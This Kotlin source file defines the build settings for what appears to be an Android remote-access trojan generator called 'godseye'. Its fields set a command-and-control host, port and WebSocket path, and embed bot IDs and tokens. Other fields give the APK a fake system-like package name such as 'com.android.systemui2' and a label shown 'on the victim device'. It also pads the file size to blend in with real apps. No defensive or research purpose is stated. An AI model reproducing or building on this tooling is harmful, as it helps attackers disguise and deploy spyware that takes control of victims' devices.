package com.godseye.generator

/**
 * Everything the generator collected from the UI.
 * Passed as one value object into ApkPatcher.
 */
data class PatchSpec(
    // C2 connection
    val c2Host:    String,
    val c2Port:    Int,
    val scheme:    String,       // "ws" or "wss"
    val wsPath:    String,       // "/ws"

    // Identity tokens embedded in config.json
    val botId:     String,
    val genId:     String,
    val tokenHash: String,

    // APK identity
    val pkgName:   String,       // e.g. "com.android.systemui2"
    val appLabel:  String,       // visible app name on the victim device

    // Icon — PNG bytes picked by user, null = keep original
    val iconPng:   ByteArray? = null,

    // ── NEW ───────────────────────────────────────────────────────────────
    // Size padding: pad the APK to this many bytes total (0 = no padding)
    // Useful for blending in with real apps that are hundreds of MB
    val targetSizeBytes: Long = 0L,

    // Version strings shown in Settings → Apps
    val versionName: String = "1.0",
    val versionCode: Int    = 1,
)
